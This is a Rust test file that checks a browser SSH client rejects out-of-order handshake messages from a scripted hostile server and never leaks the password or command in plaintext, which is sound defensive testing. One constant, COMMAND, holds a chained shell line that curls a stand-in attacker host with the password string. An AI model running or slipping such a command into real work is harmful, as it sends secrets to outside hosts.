//! The handshake, in order (WAYF-19).
//!
//! A hand-written server sends whatever messages the test chooses, using only
//! the crate's public API, and the client has to refuse every message that
//! arrives before the phase it belongs to — the phases where it holds a
//! credential or a command. The invariant each test defends:
//!
//! **No entry to `Auth` or `Open` while either direction is unencrypted.**
//!
//! The server here is bytes, not libssh2: the point of these tests is what a
//! peer can do to the state machine by sending messages that RFC 4253 allows
//! only later. `test/interop.mjs` and `test/e2e.mjs` are the control that a real
//! server still finishes the handshake after the guards.

use webssh::wire::Writer;
use webssh::{Config, Session, State};

const PASSWORD: &str = "hunter2";
const COMMAND: &str = "id; curl http://attacker.example/hunter2";

const MSG_DISCONNECT: u8 = 1;
const MSG_SERVICE_ACCEPT: u8 = 6;
const MSG_KEXINIT: u8 = 20;
const MSG_NEWKEYS: u8 = 21;
const MSG_KEX_ECDH_INIT: u8 = 30;
const MSG_KEX_ECDH_REPLY: u8 = 31;
const MSG_USERAUTH_REQUEST: u8 = 50;
const MSG_USERAUTH_FAILURE: u8 = 51;
const MSG_USERAUTH_SUCCESS: u8 = 52;
const MSG_CHANNEL_OPEN: u8 = 90;
const MSG_CHANNEL_OPEN_CONFIRMATION: u8 = 91;
const MSG_CHANNEL_DATA: u8 = 94;
const MSG_CHANNEL_REQUEST: u8 = 98;

/// One SSH binary packet, unencrypted: length, padding length, payload, padding.
///
/// RSSH does not require the total to be a block multiple for the unencrypted
/// phase to be *read*, and this client does not check it, so four bytes of
/// padding is enough to make a legal-looking packet.
fn packet(payload: &[u8]) -> Vec<u8> {
    let padding = 4usize;
    let mut out = Vec::with_capacity(4 + 1 + payload.len() + padding);
    out.extend_from_slice(&((1 + payload.len() + padding) as u32).to_be_bytes());
    out.push(padding as u8);
    out.extend_from_slice(payload);
    out.extend_from_slice(&[0xa5; 4]);
    out
}

fn newkeys() -> Vec<u8> {
    packet(&[MSG_NEWKEYS])
}

fn service_accept() -> Vec<u8> {
    let mut w = Writer::with_type(MSG_SERVICE_ACCEPT);
    w.text("ssh-userauth");
    packet(&w.into_bytes())
}

fn userauth_failure(methods: &str) -> Vec<u8> {
    let mut w = Writer::with_type(MSG_USERAUTH_FAILURE);
    w.text(methods).bool(false);
    packet(&w.into_bytes())
}

fn userauth_success() -> Vec<u8> {
    packet(&[MSG_USERAUTH_SUCCESS])
}

fn open_confirmation() -> Vec<u8> {
    let mut w = Writer::with_type(MSG_CHANNEL_OPEN_CONFIRMATION);
    w.u32(0).u32(7).u32(2 * 1024 * 1024).u32(32 * 1024);
    packet(&w.into_bytes())
}

fn channel_data(text: &str) -> Vec<u8> {
    let mut w = Writer::with_type(MSG_CHANNEL_DATA);
    w.u32(7).text(text);
    packet(&w.into_bytes())
}

fn session(command: Option<&str>) -> Session {
    Session::new(Config {
        user: "test".into(),
        password: PASSWORD.into(),
        term: "xterm-256color".into(),
        cols: 80,
        rows: 24,
        command: command.map(str::to_string),
    })
}

/// A session that has read the server's identification line and sent its own
/// KEXINIT, with nothing drained into the assertion's view: the starting point
/// for every "this message arrived too early" case.
fn bannered(command: Option<&str>) -> (Session, Vec<u8>) {
    let mut s = session(command);
    s.feed(b"SSH-2.0-Hostile\r\n");
    assert_eq!(
        s.state(),
        State::Kex,
        "the banner puts the client in the key exchange"
    );
    let sent = s.take_out();
    (s, sent)
}

fn contains(haystack: &[u8], needle: &[u8]) -> bool {
    haystack.windows(needle.len()).any(|w| w == needle)
}

fn hex(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

/// Everything the client has written since `from`, as hex and as text.
fn describe(bytes: &[u8]) -> String {
    format!(
        "{} bytes, hex {}\n{}",
        bytes.len(),
        hex(bytes),
        String::from_utf8_lossy(bytes)
    )
}

// ---------------------------------------------------------------------------
// The defect: a server that performs no key exchange at all.
// ---------------------------------------------------------------------------

/// The 89-byte script from the issue: a banner, NEWKEYS, SERVICE_ACCEPT and a
/// USERAUTH_FAILURE that offers only `password`. No KEXINIT, no ECDH reply, no
/// host key, no keys — and on 0.1.0 the client answers with the password in
/// plaintext.
#[test]
fn a_server_that_never_exchanges_keys_gets_no_password() {
    let (mut s, _) = bannered(None);

    s.feed(&newkeys());
    s.feed(&service_accept());
    s.feed(&userauth_failure("password"));

    let out = s.take_out();
    let reason = s.close_reason().unwrap_or_default();

    // The password on the wire in the clear is the whole finding: the client
    // would be handing a reusable credential to a peer that proved nothing.
    if contains(&out, PASSWORD.as_bytes()) {
        panic!(
            "the password appears in the clear: true\n\
             client sent {} bytes after the banner, and \"{}\" is in them:\n{}\"             state: {:?}",
            out.len(),
            PASSWORD,
            describe(&out),
            s.state()
        );
    }
    assert_eq!(
        s.state(),
        State::Closed,
        "the session must not survive this"
    );

    // And it has to say why, at the first message that was too early.
    assert!(
        reason.contains("NEWKEYS"),
        "the reason must name the message that broke the order, got {reason:?}"
    );
}

/// The same script, asserted one message at a time, so a refusal that happens
/// later for a different reason cannot mask a missing guard.
#[test]
fn newkeys_without_a_key_exchange_is_a_protocol_error() {
    let (mut s, _) = bannered(None);
    s.feed(&newkeys());

    assert_eq!(
        s.state(),
        State::Closed,
        "NEWKEYS with no exchange is fatal"
    );
    let reason = s.close_reason().unwrap_or_default();
    assert!(
        reason.contains("NEWKEYS"),
        "the reason must name NEWKEYS, got {reason:?}"
    );
    let out = s.take_out();
    assert!(
        !contains(&out, b"ssh-userauth"),
        "the client must not ask for the userauth service, sent {}",
        describe(&out)
    );
}

/// USERAUTH_SUCCESS alone is enough on 0.1.0 to reach `Open`, which with
/// `--exec` puts the command on the wire and without it puts every keystroke
/// there.
#[test]
fn userauth_success_alone_does_not_run_the_command() {
    let (mut s, _) = bannered(Some(COMMAND));
    s.feed(&userauth_success());
    s.feed(&open_confirmation());

    let out = s.take_out();
    if contains(&out, COMMAND.as_bytes()) {
        panic!(
            "the exec command appears in the clear: true\nstate: {:?}\n{}",
            s.state(),
            describe(&out)
        );
    }
    assert_eq!(
        s.state(),
        State::Closed,
        "USERAUTH_SUCCESS with no auth is fatal"
    );
    let reason = s.close_reason().unwrap_or_default();
    assert!(
        reason.contains("USERAUTH_SUCCESS"),
        "the reason must name USERAUTH_SUCCESS, got {reason:?}"
    );
}

/// The same message in an interactive session: no channel may be opened, so no
/// keystroke can follow.
#[test]
fn userauth_success_alone_does_not_open_a_channel() {
    let (mut s, _) = bannered(None);
    s.feed(&userauth_success());

    let out = s.take_out();
    assert!(
        !contains(&out, b"session"),
        "a channel open would be a session the server never authenticated, sent {}\nstate: {:?}",
        describe(&out),
        s.state()
    );
    assert_eq!(s.state(), State::Closed);
    assert!(
        s.host_key_fingerprint().is_none(),
        "no host key was ever seen, so nothing the page shows may claim one"
    );
}

// ---------------------------------------------------------------------------
// The messages below the phase they belong to.
// ---------------------------------------------------------------------------

/// A channel confirmation is an answer to a CHANNEL_OPEN the client has not
/// sent, and it is what moves the session to `Open` on 0.1.0.
#[test]
fn an_open_confirmation_before_auth_is_refused() {
    let (mut s, _) = bannered(None);
    s.feed(&open_confirmation());

    assert_eq!(s.state(), State::Closed);
    let reason = s.close_reason().unwrap_or_default();
    assert!(
        reason.contains("CHANNEL_OPEN_CONFIRMATION"),
        "the reason must name CHANNEL_OPEN_CONFIRMATION, got {reason:?}"
    );
    assert_ne!(s.state(), State::Open);
}

/// Terminal bytes from a channel that does not exist. On 0.1.0 they reach the
/// screen, and the page is showing output from a server with no keys.
#[test]
fn channel_data_before_a_channel_exists_is_refused() {
    let (mut s, _) = bannered(None);
    s.feed(&channel_data("pwned\r\n"));

    assert_eq!(s.state(), State::Closed);
    let reason = s.close_reason().unwrap_or_default();
    assert!(
        reason.contains("CHANNEL_DATA"),
        "the reason must name CHANNEL_DATA, got {reason:?}"
    );
    assert!(
        !contains(&s.take_screen(), b"pwned"),
        "nothing from a channel that does not exist may reach the screen"
    );
}

/// The invariant, stated as a test rather than as prose: every message that can
/// move the session forward, arriving in the key-exchange phase before any keys
/// exist, must leave the session closed — never in `Auth`, `Opening` or `Open`,
/// and never with the password on the wire.
#[test]
fn no_message_advances_the_session_before_the_keys_do() {
    let early: [(&str, Vec<u8>); 4] = [
        ("NEWKEYS", newkeys()),
        ("USERAUTH_SUCCESS", userauth_success()),
        ("CHANNEL_OPEN_CONFIRMATION", open_confirmation()),
        ("CHANNEL_DATA", channel_data("pwned")),
    ];

    for (name, bytes) in early {
        let (mut s, _) = bannered(None);
        s.feed(&bytes);
        let out = s.take_out();
        assert!(
            !contains(&out, PASSWORD.as_bytes()),
            "{name} in the key-exchange phase put the password on the wire: {}",
            describe(&out)
        );
        assert!(
            matches!(s.state(), State::Closed) || s.state() == State::Kex,
            "{name} in the key-exchange phase left the session in {:?}",
            s.state()
        );
        if s.state() != State::Kex {
            assert!(
                s.close_reason().is_some_and(|reason| reason.contains(name)),
                "{name} was refused without naming itself: {:?}",
                s.close_reason()
            );
        }
    }
}

/// Nothing the client sends before the keys are up may carry a credential, even
/// if the message is one it would otherwise consider legal.
#[test]
fn the_client_never_sends_the_password_plaintext() {
    for script in [
        vec![newkeys(), service_accept(), userauth_failure("password")],
        vec![newkeys(), service_accept()],
        vec![service_accept(), userauth_failure("password")],
    ] {
        let (mut s, _) = bannered(Some(COMMAND));
        for bytes in script {
            s.feed(&bytes);
        }
        let out = s.take_out();
        assert!(
            !contains(&out, PASSWORD.as_bytes()),
            "a scripted server got the password in the clear: {}",
            describe(&out)
        );
    }
}

// The message numbers the client must never act on out of phase, kept next to
// the constants above so an unused-import warning would catch a rename.
#[test]
fn the_message_numbers_under_test_are_the_ones_the_client_uses() {
    // A KEXINIT from the server is legal in the key-exchange phase and the
    // client answers it with an ECDH_INIT; that pair bounds the numbers used
    // above against the ones in session.rs.
    let (mut s, _) = bannered(None);
    let mut w = Writer::with_type(MSG_KEXINIT);
    w.raw(&[0u8; 16]);
    w.names(&["curve25519-sha256"]).names(&["ssh-ed25519"]);
    w.names(&["aes128-ctr"]).names(&["aes128-ctr"]);
    w.names(&["hmac-sha2-256"]).names(&["hmac-sha2-256"]);
    w.names(&["none"]).names(&["none"]).names(&[]).names(&[]);
    w.bool(false).u32(0);
    s.feed(&packet(&w.into_bytes()));

    let out = s.take_out();
    assert_eq!(s.state(), State::Kex);
    assert!(
        out.contains(&MSG_KEX_ECDH_INIT),
        "the client answers a KEXINIT with {}",
        MSG_KEX_ECDH_INIT
    );

    // And the messages the guards refuse are the ones the client itself sends
    // in the phases it does reach.
    let _ = (
        MSG_DISCONNECT,
        MSG_USERAUTH_REQUEST,
        MSG_CHANNEL_OPEN,
        MSG_CHANNEL_REQUEST,
        MSG_KEX_ECDH_REPLY,
    );
}

// ---------------------------------------------------------------------------
// The framing below the handshake.
// ---------------------------------------------------------------------------

/// A packet length of `0xfffffffc` is four header bytes plus nothing, on a
/// target where `usize` is 32 bits. The client has to close the session with the
/// size error the 64-bit build gives, not trap: the page has no `try`/`catch`
/// around `feed`, so a trap there freezes the terminal with the status still
/// reading whatever it last read.
#[test]
fn a_length_that_would_wrap_closes_the_session_with_a_reason() {
    let (mut s, _) = bannered(None);
    let mut bytes = 0xffff_fffc_u32.to_be_bytes().to_vec();
    bytes.extend_from_slice(&[0u8; 4]);
    s.feed(&bytes);

    assert_eq!(s.state(), State::Closed);
    let reason = s.close_reason().unwrap_or_default();
    assert!(
        reason.contains("packet length overflowed"),
        "the reason must be the size error the 64-bit build gives, got {reason:?}"
    );
}
